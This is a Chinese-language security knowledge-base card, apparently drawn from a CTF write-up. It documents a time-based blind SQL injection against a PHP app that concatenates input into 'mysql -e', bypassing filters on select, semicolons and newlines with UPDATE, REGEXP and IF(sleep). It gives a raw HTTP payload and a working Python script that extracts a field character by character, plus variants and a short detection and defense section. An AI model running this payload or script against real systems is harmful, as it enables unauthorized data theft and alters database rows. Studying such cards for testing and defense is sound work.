---
id: web-php-rce-mysql-e-injection-update-regexp-time-blind
title: mysql -e 拼接注入且 select/分号/换行被过滤：在已闭合语句后用 UPDATE + REGEXP 前缀比较 + IF(SLEEP) 做时间盲注
type: scenario
domain: web
path: web/php/rce
technique: mysql-e-injection-update-regexp-time-blind
tags:
- php
- rce
- sql-injection
- mysql
- time-blind
- regexp
- update
- command-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1169
  verified_at: '2026-12-13T16:18:05+08:00'
  notes: 已对照原文SQL注入题节源码、payload与图15核对：select/分号/@/换行及引号反引号反斜杠$过滤、固定语句分号后追加UPDATE、REGEXP前缀+IF(sleep(1))时间盲注、逐字符字符集与提取流程均一致；库名用通用占位符、卡内无题名与flag值；未填versions（原文无版本）；与同场景换行逃逸卡机制不同，--force保留成立。未验证点：未复跑盲注脚本。
url: /docs/web/php/rce/web-php-rce-mysql-e-injection-update-regexp-time-blind/
draft: false
kb_aliases:
- UPDATE REGEXP IF sleep 盲注
- 无 select 无分号时间盲注
- mysql -e 注入时间盲注
- 正则前缀爆破
- update blind sqli
---

## 一句话结论

当 PHP 用 `system()`/`shell_exec()` 把用户输入拼进 `mysql -e "use db;select '...';" . $input`，并用黑名单拦掉 `select`、分号、`@`、换行与引号/反引号/反斜杠/`$` 时，注入点仍位于固定语句已闭合之后，可直接追加 `UPDATE` 语句；用 `WHERE data REGEXP '^已知前缀' AND IF(data REGEXP '^已知前缀+猜测字符',sleep(1),1)` 让猜测正确时服务端休眠，按前缀逐字符做时间盲注即可把目标字段完整取出（原文用该法逐字符推出 flag）。

## 原理

- **注入点已在语句边界之后**：固定部分 `use db;select '...';` 自带分号，拼接点位于其后；payload 自身不需要 `;` 或 `select` 就能作为一条完整 SQL 语句执行，因此分号/select 黑名单不构成阻断。
- **UPDATE 提供布尔-时间表达式**：`UPDATE flag SET id='x' WHERE data REGEXP '^已知' AND IF(data REGEXP '^猜测',sleep(1),1)`——`REGEXP '^前缀'` 是锚定正则前缀比较，`IF(cond, sleep(1), 1)` 在条件为真时休眠 1 秒，响应时间差即布尔真值。
- **为什么用 REGEXP**：被过滤的是 `select`、`;`、`@`、换行与引号/反引号/反斜杠/`$`；`UPDATE`、`SET`、`WHERE`、`REGEXP`、`IF`、`sleep`、`^`、圆括号都可用，正则前缀比较天然适合逐字符爆破（等价于字符串前缀匹配）。
- **时间盲注不依赖回显**：mysql 客户端在 `-e` 批量模式执行注入语句，输出回显与否都不影响判定；只看请求耗时是否超过 1 秒。
- **为什么成立**：过滤把注意力放在 `select` 与语句分隔符上，但注入点本身已处于语句边界之后，任何 DML 都能执行；时间侧信道只需要条件表达式与 `sleep`。
- 注意：UPDATE 语句会真实改写满足条件的行（原文把字段改成固定值），对真实目标可能破坏数据，测试时应使用可写测试库或选择无害列。

## 触发条件

- Web 应用用 `system`/`shell_exec` 执行 `mysql -e`，输入被拼进双引号字符串，且固定 SQL 在注入点前已有分号/语句结束。
- 黑名单拦截 `select`、分号、`@`、换行（阻断换行客户端命令逃逸）以及引号、反引号、反斜杠、`$`。
- 注入语句可引用已知表/列（原文目标表含整条 flag 的字段），数据库用户具备 UPDATE 权限。
- 响应耗时可测量（无回显亦可）。

## 利用步骤

1. 确认过滤与注入点：`select`、`;`、`@`、换行被拦，`UPDATE`、`REGEXP`、`IF`、`sleep`、`^`、括号可用；注入点位于固定语句分号之后。
2. 确定已知前缀（让 `REGEXP '^已知前缀'` 为真，限定参与判断的行），先测首字符候选集是否为真。
3. 对字符集（数字、大写字母、`-`、`_`、小写字母、`{}`）逐字符发送 payload，记录响应时间；超过 1 秒即命中，把该字符并入已知前缀继续下一位。
4. 直到命中 `}` 或达到预期长度，得到完整字段值（原文据此拿到完整 flag）。
5. 全程使用只读性条件判断即可；若要避免改数据，可在测试库验证或在事务中执行并回滚。

## PoC

```http
GET /?sql=UPDATE flag SET id='x' WHERE data REGEXP '^已知前缀' AND IF(data REGEXP '^已知前缀<猜测字符>',sleep(1),1) HTTP/1.1
Host: target
```

逐字符爆破的最小脚本（字符集与长度按目标调整）：

```python
import requests, time

url = "http://target/"
charset = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_-abcdefghijklmnopqrstuvwxyz{}"
known = ""
for i in range(1, 100):
    for ch in charset:
        payload = ("UPDATE flag SET id='x' WHERE data REGEXP '^<已知前缀>' "
                   "AND IF(data REGEXP '^{}',sleep(1),1)").format(known + ch)
        start = time.time()
        requests.get(url, params={"sql": payload})
        if time.time() - start > 1:
            known += ch
            break
```

说明：原文以 1 秒 sleep 与响应耗时阈值完成逐字符提取；PoC 用占位表名/列名/前缀整理，未在本机执行。

## 变体与关联

- 变体：把 `REGEXP '^前缀'` 换成 `LIKE '前缀%'`、`SUBSTR(...)=...` 等未被过滤的布尔表达式；`IF` 也可换成 `AND sleep(1)` 直接短路。
- 变体：若 UPDATE 不可用，可在已闭合语句后用 INSERT/REPLACE 构造类似条件副作用，或利用 `IF` 出现在可 SELECT 的表达式外。
- 关联：[[web-php-rce-mysql-client-command-newline-breakout]]（同一 mysql -e 拼接场景：换行未被过滤时用客户端 `system` 命令直接 RCE，及 DELIMITER+HANDLER 无 select/分号读表；本卡针对换行与 select 均被过滤、且无回显时的时间盲注变体）。
- 边界：newline 可达时换行客户端命令更直接；数据库用户无 UPDATE 权限、目标字段未知或响应耗时不稳定（网络抖动）时该法受限。

## 检测与防御

- 检测：`mysql -e` 命令行中出现 `UPDATE ... REGEXP ... IF(...sleep...)` 等拼接痕迹；同一来源对 `?sql=` 参数高频发送相似 payload 且伴随约 1 秒级响应差异；数据库出现非业务来源的 UPDATE 语句。
- 防御：不要拼接用户输入执行 mysql 客户端命令，改用参数化 API 或预编译；对输入做严格白名单校验（仅允许数字/固定枚举）；数据库账号最小权限（去 UPDATE/DELETE）；应用层限制请求频率并对响应时间异常做监控。
